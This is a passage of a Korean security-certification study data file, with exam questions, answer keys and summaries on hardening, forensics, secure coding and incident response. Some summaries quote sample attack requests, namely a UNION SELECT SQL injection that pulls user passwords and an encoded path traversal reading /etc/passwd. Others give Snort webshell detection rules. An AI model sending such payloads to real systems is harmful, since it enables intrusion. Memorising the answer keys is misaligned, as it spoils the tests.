      "prompt": "[웹 보안 설정] HTTP Strict Transport Security(HSTS) 헤더를 웹서버 응답에 적용할 때 브라우저가 최소 1년(31536000초) 동안 모든 하위 도메인을 포함하여 HTTPS 접속만을 강제하도록 설정하는 헤더 지시문 전체를 작성하시오.",
      "choices": [
        "Access-Control-Allow-Origin: https://example.com",
        "Cache-Control: no-store, no-cache, must-revalidate",
        "X-Frame-Options: DENY; X-XSS-Protection: 1",
        "Content-Security-Policy: default-src https:",
        "Strict-Transport-Security: max-age=31536000; includeSubDomains"
      ],
      "answer": 5,
      "explanation": "[실무 모범답안]\nStrict-Transport-Security: max-age=31536000; includeSubDomains; preload\n- max-age=31536000: 1년(초 단위)\n- includeSubDomains: 모든 서브도메인에도 동일 강제 적용\n- preload: 브라우저 내장 HSTS 프리로드 목록 등록 지원",
      "type": "essay"
    },
    {
      "id": "prac_r4_q17",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[DDoS 방어] DNS 증폭 디도스(DNS Amplification DDoS) 공격을 무력화하기 위해 사내 공인 DNS 서버에서 외부 임의 사용자의 재귀 질의(Recursion)를 차단하는 BIND 설정 파일(named.conf)의 지시자는 무엇인가?",
      "choices": [
        "directory \"/var/named\";",
        "listen-on port 53 { any; };",
        "zone \".\" IN { type hint; };",
        "recursion no;",
        "dnssec-enable no;"
      ],
      "answer": 4,
      "explanation": "[실무 모범답안]\n사내 도메인의 권한(Authoritative) DNS 서버는 외부 인터넷 사용자에 대해 재귀적 질의를 수행할 필요가 없습니다. named.conf의 options 블록에 'recursion no;' 또는 'allow-recursion { trusted_network; };'를 설정하여 Open Resolver 악용을 차단합니다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q18",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[개인정보 기술적 보호조치] 고유식별정보(주민등록번호 등)를 저장할 때 암호화 적용 대상 저장소 3가지와 적용해야 하는 안전한 암호화 알고리즘 요건을 기술하시오.",
      "choices": [
        "저장소: 네트워크 스위치 설정값 / 알고리즘: RC4",
        "저장소: DNS 레코드 / 알고리즘: DES(56비트)",
        "저장소: DB, 로그·백업 파일, PC·단말기 파일 / 알고리즘: 안전한 대칭키 암호화",
        "저장소: 웹 브라우저 캐시 / 알고리즘: Base64 인코딩",
        "저장소: RAM 메모리만 대상 / 알고리즘: MD5 해시"
      ],
      "answer": 3,
      "explanation": "[실무 모범답안]\n1. 암호화 대상 저장소: 데이터베이스(DB), 업무용 PC(하드디스크), 모바일 단말기, 보조저장매체(백업 테이프, USB), 로그 파일 등.\n2. 암호화 요건: 국가 표준 또는 국제적으로 공인된 안전한 양방향 대칭 암호화 알고리즘(AES, ARIA, SEED 등 128비트 이상, 권장 256비트)을 적용해야 한다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q19",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[네트워크 모니터링] tcpdump 도구를 사용하여 eth0 인터페이스에서 IP가 192.168.1.100이고 TCP 80번 포트로 오가는 패킷 중 SYN 플래그만 설정되어 있는 패킷을 캡처하기 위한 필터링 표현식은?",
      "choices": [
        "tcpdump -i eth0 'tcp port 80' (포트 조건만 지정한 표현식)",
        "tcpdump -i eth0 'host 192.168.1.100 and tcp port 80' (SYN 조건 없음)",
        "tcpdump -i eth0 -w dump.pcap 'tcp[13] & 2 != 0'",
        "tcpdump -i eth0 'host 192.168.1.100 and tcp port 80 and tcp[tcpflags]&tcp-syn!=0'",
        "tcpdump -X -i eth0 'host 192.168.1.100 and tcp port 80'"
      ],
      "answer": 4,
      "explanation": "[실무 모범답안]\ntcpdump -i eth0 'host 192.168.1.100 and tcp port 80 and (tcp[tcpflags] & tcp-syn != 0)'\nTCP 헤더 13번째 바이트의 플래그 비트 중 SYN 비트를 비트마스킹(&)하여 SYN Flooding 패킷을 정밀하게 추출합니다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q20",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[SW 개발보안] 비밀번호를 단방향 해시 암호화할 때 레인보우 테이블 공격을 방어하기 위해 사용하는 솔트(Salt)의 올바른 생성 및 관리 방식으로 가장 적절한 것은?",
      "choices": [
        "솔트 길이를 1바이트로 고정해 사용한다.",
        "모든 사용자에게 동일한 사내 고정 문자열을 솔트로 적용한다.",
        "사용자마다 16바이트 이상 고유 솔트를 생성해 해시값과 함께 저장한다",
        "솔트로 사용자의 아이디를 그대로 사용해도 된다.",
        "솔트 값을 암호화해 별도 서버에 숨겨 둔다."
      ],
      "answer": 3,
      "explanation": "[실무 모범답안]\n솔트는 사용자마다 고유하고 예측 불가능한 난수(SecureRandom, 최소 16바이트 이상)로 생성되어야 동일한 패스워드를 가진 사용자들의 해시값이 서로 달라지며, 레인보우 테이블 공격이 원천 무력화됩니다. 솔트는 공개되어도 안전하므로 해시값과 함께 평문으로 저장됩니다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q21",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[침해사고 분석] 리눅스 시스템에서 공격자가 /tmp 디렉토리에 백도어 셸 스크립트를 숨겨두고 삭제한 상태에서 여전히 프로세스가 백그라운드로 실행 중일 때, /proc 가상 파일시스템을 통해 삭제된 바이너리를 복구하는 명령어는?",
      "choices": [
        "cat /proc/cpuinfo (CPU 정보)",
        "cp /proc/[PID]/exe /tmp/recovered_malware",
        "kill -9 [PID] (프로세스 강제 종료)",
        "rm -rf /proc/[PID] (proc 항목 삭제)",
        "ls -l /proc (proc 목록 조회)"
      ],
      "answer": 2,
      "explanation": "[실무 모범답안]\n공격자가 파일시스템에서 원본 파일을 unlink(rm)하여 삭제했더라도 프로세스가 메모리에서 실행 중인 동안에는 /proc/[PID]/exe 심볼릭 링크가 해당 실행 파일의 메모리 이미지를 가리키므로, 이를 복사하여 악성코드 원본 바이너리를 완벽히 복구할 수 있습니다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q22",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[ISMS-P 결함판정] 심사원이 고객 상담 시스템을 점검하던 중, 상담원이 정보주체의 주민등록번호 전체(13자리)를 입력하여 조회한 화면에서 주민등록번호 전체가 마스킹 없이 그대로 표출되고 있는 사실을 확인하였다. ISMS-P 인증기준 중 위반된 기준과 올바른 개선 방안은?",
      "choices": [
        "위반 기준: 3.4.1(개인정보 파기) / 개선: 파기 대장 작성",
        "위반: 2.7.2(암호화)·3.2.3(표시제한) / 개선: 주민번호 뒤 6자리 마스킹",
        "결함 없음 (업무상 조회가 필요하므로 정당하다)",
        "위반 기준: 2.4.1(출입통제) / 개선: 전산실 출입 기록",
        "위반 기준: 1.1.1(경영진 참여) / 개선: 경영진 보고 체계"
      ],
      "answer": 2,
      "explanation": "[실무 모범답안]\n1. 위반 기준: 2.7.2(암호화 적용) 및 3.2.3(개인정보 표시제한/마스킹)\n2. 개선 대책: 개인정보 처리화면에서 주민등록번호, 계좌번호 등 고유식별정보를 표출할 때에는 업무상 필수적인 경우를 제외하고는 마스킹(생년월일 6자리 제외 뒷자리 *** 처리)하여 표출하고, 마스킹 해제 시에는 사유 입력 및 책임자 승인 이력을 기록해야 한다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q23",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[시스템 보안 점검] 리눅스 시스템에서 일반 계정(UID 1000 이상) 중 패스워드가 설정되어 있지 않아 패스워드 없이 로그인이 가능한 취약 계정을 /etc/shadow 파일에서 점검하는 명령어와 그 원리는?",
      "choices": [
        "awk -F: ' {print $1}' /etc/shadow",
        "cat /etc/passwd (계정 목록 확인)",
        "chmod 777 /etc/shadow (권한 완화)",
        "ls -l /etc/shadow (권한 표시 확인)",
        "useradd -m test (테스트 계정 생성)"
      ],
      "answer": 1,
      "explanation": "[실무 모범답안]\n/etc/shadow 파일의 두 번째 필드는 암호화된 비밀번호입니다. 이 필드가 비어 있거나(\"\") 널 값인 경우 비밀번호 입력 없이 로그인이 가능하므로, awk나 getent 명령어로 두 번째 필드가 빈 계정을 전수 식별하여 계정 잠금(passwd -l) 또는 비밀번호 설정을 강제해야 합니다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q24",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[취약점 분석] 웹 애플리케이션에서 파라미터로 명령어를 전달받아 실행하는 시스템 명령 실행(Command Injection) 취약점을 방지하기 위한 소프트웨어 개발 보안 방안 2가지를 기술하시오.",
      "choices": [
        "1) 쿼리 문자열 암호화\n2) 전 구간 SSL·TLS 적용",
        "1) 외부 셸 호출 지양, 내장 API 사용\n2) 화이트리스트 기반 특수문자 제거",
        "1) 서비스 포트 변경\n2) 쿠키 세션 타임아웃 단축",
        "1) 패스워드 복잡도 강화\n2) OTP 2차 인증 적용",
        "1) 방화벽 룰 추가\n2) DNSSEC 서명 적용"
      ],
      "answer": 2,
      "explanation": "[실무 모범답안]\n1. 시스템 셸 명령어(exec, system)를 직접 호출하는 방식 대신 언어 자체에서 제공하는 안전한 라이브러리 API(예: 파일 복사는 FileCopy API)를 사용한다.\n2. 셸 호출이 불가피한 경우 세미콜론(;), 파이프(|), 백틱(`), 앰퍼샌드(&) 등 명령어 체이닝 문자를 철저히 필터링하고 화이트리스트 명령 인자만 허용한다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q25",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[클라우드 보안] AWS, 애저 등 퍼블릭 클라우드 환경에서 IAM(Identity and Access Management) 사용 시 최소 권한의 원칙(Principle of Least Privilege)을 준수하기 위한 3대 핵심 보안 수칙을 기술하시오.",
      "choices": [
        "1) 암호키 자동 로테이션 차단\n2) 루트 계정 액세스 키 재사용\n3) MFA 비활성화",
        "1) 모든 권한을 AdministratorAccess로 통일\n2) 루트 계정 액세스 키를 깃허브에 공유\n3) MFA 해제",
        "1) 패스워드 없이 로그인 허용\n2) 모든 S3 버킷 Public 개방\n3) VPC·보안그룹 제거",
        "1) 루트 계정 일상 사용 금지·MFA 필수\n2) 개별 IAM 계정·역할 기반 임시 자격증명\n3) 와일드카드(*) 금지·최소 정책",
        "1) 로그 기능(CloudTrail) 비활성화로 성능 향상\n2) 보안그룹 0.0.0.0/0 허용\n3) 액세스 키 하드코딩"
      ],
      "answer": 4,
      "explanation": "[실무 모범답안]\n1. 최상위 루트 계정은 일상 업무에 사용하지 않고 잠금 및 강력한 하드웨어 MFA를 적용한다.\n2. 장기 액세스 키(Access Key) 대신 임시 자격증명을 제공하는 IAM Role(역할)을 사용한다.\n3. 와일드카드(Action: \"*\") 권한을 금지하고 실제 수행할 작업에만 국한된 최소 권한 정책(Least Privilege Policy)을 부여한다.",
      "type": "essay"
    }
  ],
  "summaries": [
    {
      "type": "content",
      "category": "system",
      "category_name": "시스템 보안",
      "title": "리눅스 침해사고 분석 및 점검 필수 명령어 10선",
      "badge": "실기 단답·실무",
      "points": [
        "<code>find / -perm -4000 -type f</code>: SetUID가 설정된 파일을 전수 검색하여 권한 상승 백도어 식별.",
        "<code>netstat -antp</code>: 활성 소켓, 포트 번호(숫자 n), 프로토콜, PID 및 실행 프로그램 이름(p) 확인.",
        "<code>find / -mtime -1</code>: 최근 24시간 이내에 내용이 수정된 파일 검색 (악성코드 침투 시점 추적).",
        "<code>chattr +i [파일]</code>: root 권한자라 할지라도 파일 삭제, 수정, 이름 변경을 원천 잠금(Immutable).",
        "<code>lastlog</code>: /var/log/lastlog 파일을 읽어 시스템 내 모든 계정의 최근 로그인 시간과 IP 확인.",
        "<code>sha256sum [파일]</code>: 무결성 검증을 위한 SHA-256 해시값 생성 및 Tripwire DB 대조.",
        "<code>crontab -l -u [계정]</code>: /var/spool/cron 디렉토리의 사용자별 주기적 자동 실행 백도어 점검.",
        "<code>ps -ef | grep [의심프로세스]</code> 및 <code>ls -l /proc/[PID]/exe</code>: 숨겨진 프로세스의 실제 실행 파일 경로 확인.",
        "<code>tcpdump -i eth0 -nn 'port 80 and host 192.168.1.100'</code>: 특정 포트와 호스트 간 실시간 원시 패킷 덤프.",
        "<code>icacls (윈도우)</code>: NTFS 접근 제어 목록(ACL) 확인 및 수정 (Linux의 chmod/chown 대응)."
      ]
    },
    {
      "type": "content",
      "category": "system",
      "category_name": "시스템 보안",
      "title": "서버 및 네트워크 주요 보안 설정 파라미터 족보",
      "badge": "실기 단답·실무",
      "points": [
        "<code>umask 027</code>: 파일 생성 기본 권한 640(-rw-r-----), 디렉토리 750(drwxr-x---) 강제 설정.",
        "<code>/etc/ssh/sshd_config</code>: <code>PermitRootLogin no</code> (root 직접 접속 차단), <code>PasswordAuthentication no</code> (공개키 인증 강제).",
        "<code>httpd.conf (Apache)</code>: <code>Options -Indexes</code> (디렉토리 리스팅 제거), <code>ServerTokens Prod</code> (상세 버전 은닉).",
        "<code>nginx.conf (Nginx)</code>: <code>server_tokens off;</code>, <code>add_header X-Frame-Options DENY;</code> (클릭재킹 방지).",
        "<code>/etc/hosts.allow & hosts.deny</code>: TCP Wrapper 접근 제어. allow 파일이 우선 적용된 후 deny 파일 적용.",
        "<code>/etc/login.defs</code>: <code>PASS_MAX_DAYS 90</code>, <code>PASS_MIN_DAYS 1</code>, <code>PASS_WARN_AGE 7</code> 패스워드 만료 주기.",
        "<code>/etc/sudoers</code>: 특정 계정에 패스워드 없이 root 권한을 부여하는 취약 설정(NOPASSWD: ALL) 점검 및 제거."
      ]
    },
    {
      "type": "content",
      "category": "app",
      "category_name": "애플리케이션 보안",
      "title": "웹 침해사고 로그 분석(SQLi·Path Traversal) 및 Snort 룰 작성",
      "badge": "실기 서술·실무",
      "points": [
        "<strong>Union-Based SQLi 로그:</strong> <code>GET /view.php?id=1%20UNION%20SELECT%20null,username,password%20FROM%20users--%20 HTTP/1.1</code> -> 공백 인코딩(%20), UNION SELECT 키워드, information_schema 조회 식별.",
        "<strong>Path Traversal 로그:</strong> <code>GET /down.jsp?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd HTTP/1.1</code> -> %2e%2e%2f(상위 경로 ../) 디코딩 및 시스템 기밀 파일(/etc/passwd) 탈취 패턴 분석.",
        "<strong>WebShell 업로드 탐지 Snort 룰 작성 표준:</strong>",
        "<code>alert tcp any any -> 192.168.1.100 80 (msg:\"WebShell JSP Upload\"; content:\"multipart/form-data\"; content:\".jsp\"; nocase; sid:1000001;)</code>",
        "<code>alert tcp any any -> 192.168.1.100 80 (msg:\"WebShell Execution - cmd.jsp\"; content:\"cmd.jsp\"; nocase; content:\"cmd=\"; distance:0; sid:1000002;)</code>"
      ]
    },
    {
      "type": "content",
      "category": "app",
      "category_name": "애플리케이션 보안",
      "title": "SW 개발보안(시큐어코딩) 47개 보안약점 핵심 가이드",
      "badge": "실기 서술·실무",
      "points": [
        "<strong>1. SQL Injection:</strong> 반드시 파라미터 바인딩을 지원하는 PreparedStatement 사용. (취약: <code>Statement.executeQuery(\"...'\" + id + \"'\")</code>).",
        "<strong>2. XSS (크로스사이트 스크립팅):</strong> HTML Entity 치환(&lt;, &gt;, &amp;, &quot;) 라이브러리 사용 및 JSTL <code>&lt;c:out escapeXml=\"true\"&gt;</code> 적용.",
        "<strong>3. 파일 업로드 보안 3대 수칙:</strong> 화이트리스트 확장자 검증, UUID 파일명 난수화 변경 저장, 업로드 디렉토리 실행 권한(No-Exec) 박탈.",
        "<strong>4. 파일 다운로드 보안:</strong> 경로 조작 문자('../') 제거 및 <code>getCanonicalPath()</code>로 다운로드 루트 범위 검증.",
        "<strong>5. 취약한 난수 생성:</strong> 예측 가능한 <code>java.util.Random</code> 대신 암호학적으로 안전한 <code>java.security.SecureRandom</code> 클래스 사용.",
        "<strong>6. 패스워드 암호화 저장:</strong> 고속 해시(MD5/SHA) 단독 사용 금지, <code>PBKDF2 / bcrypt / Argon2</code> 기반 솔트 및 키 스트레칭 필수 적용."
      ]
    },
    {
      "type": "content",
      "category": "law",
      "category_name": "디지털 포렌식 & 법률",
      "title": "디지털 포렌식 5대 원칙 및 휘발성 데이터 수집 순서",
      "badge": "실기 서술·실무",
      "points": [
        "<strong>디지털 포렌식 5대 기본 원칙:</strong>",
        "1. <code>정당성의 원칙</code>: 적법 절차에 따라 영장 또는 동의 하에 수집.",
        "2. <code>재현성의 원칙</code>: 동일 조건에서 동일한 분석 도구 적용 시 동일한 결과 도출.",
        "3. <code>신속성의 원칙</code>: 휘발성 데이터 소실 전 신속하게 증거 확보.",
        "4. <code>연계보관성의 원칙 (Chain of Custody)</code>: 수집, 이송, 보관, 분석, 법정 제출 전 과정의 담당자 및 상태가 연속적으로 문서화 증명.",
        "5. <code>무결성의 원칙</code>: 수집 당시의 해시값(SHA-256)과 법정 제출 시 해시값이 100% 일치해야 함.",
        "<strong>휘발성 데이터 수집 순서 (Order of Volatility):</strong>",
        "1. CPU 레지스터 및 캐시 메모리 -> 2. 물리적 RAM 메모리 -> 3. 활성 네트워크 연결 및 소켓 상태 -> 4. 임시 파일 및 스왑 공간 -> 5. 하드디스크 비휘발성 파일시스템 -> 6. 원격 백업 미디어."
      ]
    },
    {
      "type": "content",
      "category": "network",
      "category_name": "네트워크 보안",
      "title": "리눅스 iptables 방화벽 패킷 필터링 문법 및 체인 구조",
      "badge": "실기 단답·실무",
      "points": [
        "<strong>3대 기본 테이블:</strong> filter (기본 패킷 필터링), nat (IP/포트 주소 변환), mangle (특수 패킷 변조).",
        "<strong>filter 테이블 3대 기본 체인:</strong> <code>INPUT</code> (로컬 호스트로 들어오는 패킷), <code>FORWARD</code> (호스트를 통과하는 패킷), <code>OUTPUT</code> (로컬에서 나가는 패킷).",
        "<strong>핵심 옵션:</strong> <code>-A</code> (체인 끝에 추가), <code>-I</code> (지정 위치에 삽입), <code>-D</code> (규칙 삭제), <code>-p</code> (프로토콜), <code>-s</code> (출발지 IP), <code>-d</code> (목적지 IP), <code>--sport/--dport</code> (포트), <code>-j</code> (타겟 동작).",
        "<strong>주요 타겟(-j):</strong> <code>ACCEPT</code> (허용), <code>DROP</code> (무응답 폐기), <code>REJECT</code> (거부 메시지 회신 후 폐기), <code>LOG</code> (syslog에 기록 후 다음 룰 진행)."
      ]
    },
    {
      "type": "content",
      "category": "system",
      "category_name": "시스템 보안",
      "title": "윈도우 보안 감사 정책 및 핵심 이벤트 ID 총람",
      "badge": "실기 단답형",
      "points": [
        "<code>4624</code>: 계정 로그온 성공 (Logon Type: 2-대화형 콘솔, 3-네트워크 공유, 10-원격데스크톱 RDP).",
        "<code>4625</code>: 계정 로그온 실패 (무차별 대입 공격 및 패스워드 스프레이 탐지).",
        "<code>4672</code>: 관리자 특권(Special Privileges)이 새 세션에 할당됨.",
        "<code>4720</code>: 새 사용자 계정이 생성됨 (침해 후 지속성 계정 생성 감시).",
        "<code>4726</code>: 사용자 계정이 삭제됨.",
        "<code>1102</code>: 윈도우 보안 감사 로그가 지워짐(Clear Log) - 침해사고 강력한 은폐 지표."
      ]
    },
    {
      "type": "content",
      "category": "network",
      "category_name": "네트워크 보안",
      "title": "L4 DoS 공격 유형별 패킷 패턴 분석 및 대응책",
      "badge": "실기 서술·실무",
      "points": [
        "<strong>SYN Flooding:</strong> 미완결 TCP 3-Way Handshake로 Backlog 큐 고갈 -> SYN Cookie 활성화(<code>sysctl -w net.ipv4.tcp_syncookies=1</code>).",
        "<strong>Land Attack:</strong> 출발지 IP/Port와 목적지 IP/Port가 동일 -> 출발지와 목적지가 동일한 패킷 즉시 차단 룰 적용.",
        "<strong>Smurf Attack:</strong> 피해자 IP로 위조된 ICMP Echo Request를 서브넷 브로드캐스트로 전송 -> 라우터에서 Directed Broadcast 차단(<code>no ip directed-broadcast</code>).",
        "<strong>TearDrop:</strong> IP Fragment Offset 중첩 조작 -> 최신 OS 패치 및 방화벽에서 단편화 패킷 재조합 검증."
      ]
    },
    {
      "type": "content",
      "category": "app",
      "category_name": "애플리케이션 보안",
      "title": "웹 브라우저 보안 헤더(HSTS, CSP, X-Frame-Options) 완벽 설정",
      "badge": "실기 실무",
      "points": [
        "<strong>HSTS (Strict-Transport-Security):</strong> <code>Strict-Transport-Security: max-age=31536000; includeSubDomains; preload</code> -> 1년간 무조건 HTTPS 강제.",
        "<strong>CSP (Content-Security-Policy):</strong> <code>default-src 'self'; script-src 'self' https://trusted.cdn.com; object-src 'none';</code> -> 비인가 스크립트 실행 차단.",
        "<strong>X-Frame-Options:</strong> <code>DENY</code> (어디서도 frame 불가) 또는 <code>SAMEORIGIN</code> -> 클릭재킹 UI Redressing 방어.",
        "<strong>X-Content-Type-Options:</strong> <code>nosniff</code> -> MIME 타입 스니핑 방지.",
        "<strong>Referrer-Policy:</strong> <code>strict-origin-when-cross-origin</code> -> 민감한 URL 쿼리 파라미터 외부 유출 방지."
      ]
    },
    {
      "type": "content",
      "category": "law",
      "category_name": "디지털 포렌식 & 법률",
      "title": "개인정보 안전성 확보조치 접속기록 점검 및 이상징후 기준",
      "badge": "실기 서술·실무",
      "points": [
        "<strong>접속기록 법정 항목 5가지:</strong> 1) 사용자 계정, 2) 접속일시, 3) 접속자 IP 주소, 4) 수행 업무(열람·수정·삭제 등), 5) 정보주체 식별정보.",
        "<strong>보관 기간:</strong> 기본 최소 1년 이상 (5만 명 이상 또는 고유식별정보·민감정보 처리 시 최소 2년 이상).",
        "<strong>점검 주기·방법(고시 제2026-9호, 2026. 11. 1. 시행):</strong> '월 1회 이상' 숫자 기준은 삭제됐고, 접속기록·다운로드 상황을 확인·점검할 주기와 방법, 사후조치절차를 내부 관리계획으로 정해 이행한다(제8조 제2항).",
        "<strong>점검 시 우선 확인할 이상징후 시나리오:</strong>",
        "- 단시간 내 대량 개인정보 다운로드 또는 조회 (임계치 초과)",
        "- 근무 시간 외(심야·휴일) 비정상 원격 접속 및 데이터 열람",
        "- 관리자 계정의 비인가 접속지(해외 IP, 공용망)에서의 로그인 시도",
        "- 퇴직자 계정이나 장기 미사용 계정의 활성화 및 데이터 접근"
      ]
    },
    {
      "type": "content",
      "category": "app",
      "category_name": "애플리케이션 보안",
      "title": "WebShell 업로드 방어 및 업로드 디렉토리 실행권한 제거",
      "badge": "실기 실무",
      "points": [
        "<strong>웹서버 실행권한 박탈:</strong> Apache 가상호스트 디렉토리 설정에서 <code>php_admin_flag engine off</code> (PHP 실행 중지) 또는 <code>Options -ExecCGI</code> 적용.",
        "<strong>Nginx 설정:</strong> <code>location ~* ^/upload/.*\\.(php|jsp|asp|sh)$ { deny all; }</code> 구문으로 업로드 경로 내 스크립트 직접 호출 전면 차단.",
        "<strong>저장소 분리:</strong> 웹 루트 디렉토리 외부(NAS 또는 S3 객체 스토리지)에 저장하고 파일명을 UUID 난수로 변경 저장."
      ]
    },
    {
      "type": "content",
      "category": "system",
      "category_name": "시스템 보안",
      "title": "리눅스 PAM 패스워드 복잡도 및 임계치 잠금 설정 족보",
      "badge": "실기 단답형",
      "points": [
        "<code>pam_pwquality.so</code>: <code>minlen=8 dcredit=-1 ucredit=-1 lcredit=-1 ocredit=-1</code> -> 최소 8자, 숫자/대문자/소문자/특수문자 각 1자 이상 강제.",
        "<code>pam_faillock.so (또는 pam_tally2)</code>: <code>deny=5 unlock_time=600 even_deny_root</code> -> 5회 연속 인증 실패 시 계정 10분간(600초) 잠금.",
        "<strong>잠금 확인 및 해제:</strong> <code>faillock --user [계정]</code> 확인, <code>faillock --user [계정] --reset</code> 잠금 해제."
      ]
    },
    {
      "type": "content",
      "category": "network",
      "category_name": "네트워크 보안",
      "title": "DNS 캐시 포이즈닝 원리와 DNSSEC 서명 레코드 족보",
      "badge": "실기 단답·실무",
      "points": [
        "<strong>공격 원리:</strong> 비권한 캐시 DNS 서버에 질의를 보낸 후 권한 서버 응답 전에 무작위 Transaction ID(16비트)와 소스 포트를 대량 스푸핑 전송하여 조작된 IP를 캐싱시킴.",
        "<strong>DNSSEC 4대 핵심 레코드:</strong>",
        "- <code>RRSIG</code>: DNS 리소스 레코드 세트(RRset)에 대한 암호학적 디지털 전자서명 레코드.",
        "- <code>DNSKEY</code>: RRSIG 서명을 검증하기 위한 공인 공개키 레코드 (KSK: 키 서명 키, ZSK: 존 서명 키).",
        "- <code>DS (Delegation Signer)</code>: 상위 존(TLD)에 등록된 하위 존 KSK의 SHA 해시값으로 신뢰의 사슬(Chain of Trust) 형성.",
        "- <code>NSEC / NSEC3</code>: 존재하지 않는 도메인 질의(NXDOMAIN)에 대한 부존재 증명 레코드."
      ]
    },
    {
      "type": "content",
      "category": "system",
      "category_name": "시스템 보안",
      "title": "윈도우 BitLocker 드라이브 암호화 및 TPM 부팅 무결성",
      "badge": "실기 실무",
      "points": [
        "<strong>BitLocker 작동 원리:</strong> 볼륨 전체를 AES-128/256으로 암호화하는 전체 디스크 암호화(FDE) 기술.",
        "<strong>TPM (Trusted Platform Module):</strong> 메인보드의 보안 칩에 키(VMK)를 저장하고 PCR(Platform Configuration Register) 레지스터로 부팅 펌웨어 무결성을 측정.",
        "부팅 시 펌웨어나 부트 로더가 변조되었을 경우 TPM이 복호화 키를 릴리즈하지 않아 BitLocker 복구 키 입력을 요구함."
      ]
    },
    {
      "type": "content",
      "category": "app",
      "category_name": "애플리케이션 보안",
      "title": "데이터베이스 암호화 3대 방식(API, Plug-in, TDE) 장단점",
      "badge": "실기 서술·실무",
      "points": [
        "<strong>API 방식:</strong> 애플리케이션 소스에서 암호화 API 호출 -> DB 서버 부하 없음, 애플리케이션 소스코드 수정 필요.",
        "<strong>Plug-in 방식:</strong> DBMS 내부에 플러그인(함수, 트리거)으로 설치 -> 애플리케이션 수정 최소화, DB 서버 연산 부하 증가.",
        "<strong>TDE (투명한 데이터 암호화) 방식:</strong> DBMS 커널 엔진이 파일/블록 단위로 자동 암·복호화 -> 소스코드 및 쿼리 수정 0%, 인덱스 검색 지원."
      ]
    },
    {
      "type": "content",
      "category": "law",
      "category_name": "디지털 포렌식 & 법률",
      "title": "KISA 표준 사이버 침해사고 대응 7단계 절차",
      "badge": "실기 서술·실무",
      "points": [
        "<strong>1단계 사고 전 준비:</strong> 보안 정책 수립, 관제 로그 수집 인프라 및 대응팀(CERT) 구성.",
        "<strong>2단계 사고 탐지:</strong> 침입탐지시스템(IDS/IPS), EDR, 방화벽 로그 분석을 통한 이상 징후 포착.",
        "<strong>3단계 초기 대응:</strong> 사고 통지, 침해 시스템 식별, 네트워크 물리적 격리(케이블 분리).",
        "<strong>4단계 대응 전략 수립:</strong> 사고 피해 규모 산정, 침해 원인 초기 진단, 법적 대응 여부 결정.",
        "<strong>5단계 사고 조사 및 분석:</strong> 휘발성 메모리 덤프, 디스크 이미징, 타임라인 분석, C2 IP 추적.",
        "<strong>6단계 복구 및 해결:</strong> 취약점 패치, 백도어 악성코드 제거, 무결성이 검증된 백업 데이터 복원.",
        "<strong>7단계 사후 검토 및 보고서 작성:</strong> 침해 원인 보고서 작성, 경영진 보고, 재발 방지 대책 수립."
      ]
    },
    {
      "type": "content",
      "category": "system",
      "category_name": "시스템 보안",
      "title": "리눅스 메모리 상주 악성코드 복구 및 프로세스 역추적",
      "badge": "실기 실무",
      "points": [
        "공격자가 <code>rm -f /tmp/backdoor.sh</code>로 원본을 지우고 프로세스를 백그라운드로 실행한 경우:",
        "1. <code>ps -ef | grep backdoor</code> 또는 <code>lsof +L1</code>(Unlinked 오픈 파일 검색)로 PID 확인.",
        "2. <code>ls -l /proc/[PID]/exe</code> 확인 시 <code>(deleted)</code> 표시 확인.",
        "3. <code>cp /proc/[PID]/exe /tmp/recovered_malware</code> 명령어로 메모리에 매핑된 원본 바이너리 즉시 덤프 및 복구.",
        "4. <code>sha256sum /tmp/recovered_malware</code>로 해시값 산출 후 VirusTotal 분석."
      ]
    },
    {
      "type": "content",
      "category": "network",
      "category_name": "네트워크 보안",
      "title": "SSL/TLS 중간자 공격(MITM) 및 SSL Stripping 방어",
      "badge": "실기 단답·실무",
      "points": [
        "<strong>SSL Stripping 공격:</strong> 클라이언트와 서버 간의 HTTPS 연결을 가로채어 클라이언트에게는 일반 HTTP로 다운그레이드 통신하게 만드는 공격.",
        "<strong>방어 대책:</strong>",
        "- <code>HSTS (Strict-Transport-Security)</code> 헤더를 브라우저에 등록하여 클라이언트가 애초에 HTTP 접속을 시도하지 못하게 차단.",
        "- <code>HSTS Preload</code> 리스트에 도메인을 정식 등록하여 최초 접속(First-Visit) 시에도 무조건 HTTPS 강제.",
        "- 클라이언트 인증서 기반의 <code>mTLS (상호 TLS 인증)</code> 도입."
      ]
    },
    {
      "type": "content",
      "category": "app",
      "category_name": "애플리케이션 보안",
      "title": "Cross-Site Scripting (XSS) 3대 유형 및 다계층 방어",
      "badge": "실기 서술·실무",
      "points": [
        "<strong>Stored XSS:</strong> 악성 스크립트가 게시판 DB에 저장되어 불특정 다수 방문자에게 지속적 피해 발생 (가장 위험).",
